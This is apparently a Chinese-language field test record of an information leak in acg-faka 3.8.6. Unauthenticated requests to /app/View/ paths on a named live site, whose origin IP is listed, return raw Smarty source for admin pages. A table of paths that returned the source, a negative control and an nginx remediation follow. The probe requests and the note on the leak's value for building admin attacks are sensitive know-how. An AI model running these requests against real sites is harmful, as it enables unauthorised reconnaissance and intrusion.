# acg-faka app/View Smarty 模板源码直出（实测记录）

## 目标
https://chxifk.top/ （acg-faka 3.8.6，nginx，源站 154.12.55.174）

## 核心请求 / 回显
GET /app/View/Admin/Authentication/Login.html HTTP/2
Host: chxifk.top
User-Agent: <UA>
（无 Cookie / 无 Authorization）

HTTP/2 200
content-type: text/html
content-length: 13725

<!DOCTYPE html><html lang="#{lang_code()}">
...
<title>#{t("登录")} - #{$config.title}</title>
...
#{css(["/assets/common/css/_.css","/assets/admin/css/_login.css"])}

=> 返回的是未编译 Smarty 模板源码，未经过框架渲染。

## 同法命中一览
| 路径 | 状态 | 大小 |
|---|---|---|
| /app/View/404.html | 200 | 14132 B |
| /app/View/Admin/Authentication/Login.html | 200 | 13725 B |
| /app/View/Admin/Authentication/Lock.html | 200 | 8445 B |
| /app/View/Admin/Config/Email.html | 200 | 11074 B |
| /app/View/Admin/Config/Lang.html | 200 | 3082 B |
| /app/View/Admin/Config/Security.html | 200 | 返回后台安全配置页源码 |
| /app/View/Admin/Manage/File.html | 200 | 后台文件管理页源码 |
| /app/View/Admin/Manage/Log.html | 200 | 后台日志页源码 |

官方 3.8.6 源码树中 app/View/**/*.html 共 90 个模板，本目标存在性与之一致。

## 阴性对照
GET /app/View/NoSuchTemplate.html
HTTP/2 404，body 13581 B（应用软 404 页：<html lang="zh-CN" data-state="missing">）
=> 404 与模板直出的 200 可区分，排除误报。

## 情报价值
泄露后台全部页面结构、模板函数调用（#{t()} / #{css()} / #{$config.xxx}）、
页面变量名、表单字段、前端静态资源清单 => 后台请求构造与参数枚举从黑盒变白盒。

## 修复
nginx 对 /app/ 目录 deny；或将 docroot 指向 public/，把 app/ 移出 Web 根。